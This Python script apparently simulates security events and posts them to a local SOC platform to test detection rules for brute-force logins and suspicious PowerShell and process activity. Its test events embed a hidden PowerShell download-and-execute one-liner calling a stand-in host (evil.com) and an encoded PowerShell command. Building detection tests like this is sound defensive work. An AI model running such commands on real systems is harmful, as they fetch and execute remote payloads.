import urllib.request
import json
import time
import random
import uuid
from datetime import datetime

API_URL = "http://localhost:8001/api/events/ingest"

def send_event(event_data):
    try:
        req = urllib.request.Request(API_URL, data=json.dumps(event_data).encode('utf-8'), headers={'Content-Type': 'application/json'})
        with urllib.request.urlopen(req) as response:
            print(f"Sent event: {event_data['event_type']} -> {response.status}")
    except Exception as e:
        print(f"Error: {e}")

def simulate_rule_001_and_002():
    print("--- Simulating RULE-001 & RULE-002 (Brute Force to Success) ---")
    source_ip = "192.168.1.105"
    username = "admin"
    hostname = "WIN-SRV-01"
    
    # 5 failed logins
    for _ in range(5):
        event = {
            "timestamp": datetime.utcnow().isoformat(),
            "event_type": "authentication_failure",
            "source_ip": source_ip,
            "username": username,
            "hostname": hostname
        }
        send_event(event)
        time.sleep(0.5)
        
    # Followed by success (Triggers RULE-002)
    time.sleep(1)
    event = {
        "timestamp": datetime.utcnow().isoformat(),
        "event_type": "authentication_success",
        "source_ip": source_ip,
        "username": username,
        "hostname": hostname
    }
    send_event(event)

def simulate_rule_003():
    print("--- Simulating RULE-003 (Suspicious PowerShell) ---")
    event = {
        "timestamp": datetime.utcnow().isoformat(),
        "event_type": "process_creation",
        "source_ip": "10.0.0.50",
        "username": "jdoe",
        "hostname": "DESKTOP-JD",
        "process": "powershell.exe",
        "command_line": "powershell.exe -nop -w hidden -exec bypass -c \"IEX(New-Object Net.WebClient).DownloadString('http://evil.com/payload.ps1')\""
    }
    send_event(event)

def simulate_rule_004():
    print("--- Simulating RULE-004 (Encoded PowerShell) ---")
    event = {
        "timestamp": datetime.utcnow().isoformat(),
        "event_type": "process_creation",
        "source_ip": "10.0.0.51",
        "username": "asmith",
        "hostname": "DESKTOP-AS",
        "process": "pwsh.exe",
        "command_line": "pwsh.exe -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAiAEgA..."
    }
    send_event(event)

def simulate_rule_005():
    print("--- Simulating RULE-005 (Suspicious Process Relationship) ---")
    event = {
        "timestamp": datetime.utcnow().isoformat(),
        "event_type": "process_creation",
        "source_ip": "10.0.0.52",
        "username": "msmith",
        "hostname": "DESKTOP-MS",
        "process": "cmd.exe",
        "command_line": "cmd.exe /c whoami",
        "raw_data": {
            "parent_process": "winword.exe"
        }
    }
    send_event(event)

def simulate_rule_006():
    print("--- Simulating RULE-006 (Multi-stage Correlation) ---")
    # This rule requires multiple other rules to trigger for the same user/IP in 15 mins.
    source_ip = "10.0.0.99"
    username = "hacker"
    hostname = "TARGET-SRV"
    
    # Trigger RULE-001
    for _ in range(5):
        event = {
            "timestamp": datetime.utcnow().isoformat(),
            "event_type": "authentication_failure",
            "source_ip": source_ip,
            "username": username,
            "hostname": hostname
        }
        send_event(event)
        time.sleep(0.1)
    
    time.sleep(1)
    
    # Trigger RULE-003
    event = {
        "timestamp": datetime.utcnow().isoformat(),
        "event_type": "process_creation",
        "source_ip": source_ip,
        "username": username,
        "hostname": hostname,
        "process": "powershell.exe",
        "command_line": "powershell.exe -w hidden -c whoami"
    }
    send_event(event)

    time.sleep(1)
    
    # Trigger RULE-005
    event = {
        "timestamp": datetime.utcnow().isoformat(),
        "event_type": "process_creation",
        "source_ip": source_ip,
        "username": username,
        "hostname": hostname,
        "process": "cmd.exe",
        "command_line": "cmd.exe /c ipconfig",
        "raw_data": {
            "parent_process": "excel.exe"
        }
    }
    send_event(event)

def simulate_all():
    simulate_rule_001_and_002()
    time.sleep(2)
    simulate_rule_003()
    time.sleep(2)
    simulate_rule_004()
    time.sleep(2)
    simulate_rule_005()
    time.sleep(2)
    simulate_rule_006()

if __name__ == "__main__":
    print("SOC Platform Traffic Simulator")
    print("1. Simulate RULE-001 & 002 (Brute Force)")
    print("2. Simulate RULE-003 (Suspicious PowerShell)")
    print("3. Simulate RULE-004 (Encoded PowerShell)")
    print("4. Simulate RULE-005 (Suspicious Process)")
    print("5. Simulate RULE-006 (Multi-stage Correlation)")
    print("6. Simulate All")
    
    choice = input("Enter choice (1-6) [default=6]: ").strip()
    if not choice or choice == '6':
        simulate_all()
    elif choice == '1':
        simulate_rule_001_and_002()
    elif choice == '2':
        simulate_rule_003()
    elif choice == '3':
        simulate_rule_004()
    elif choice == '4':
        simulate_rule_005()
    elif choice == '5':
        simulate_rule_006()
    else:
        print("Invalid choice.")
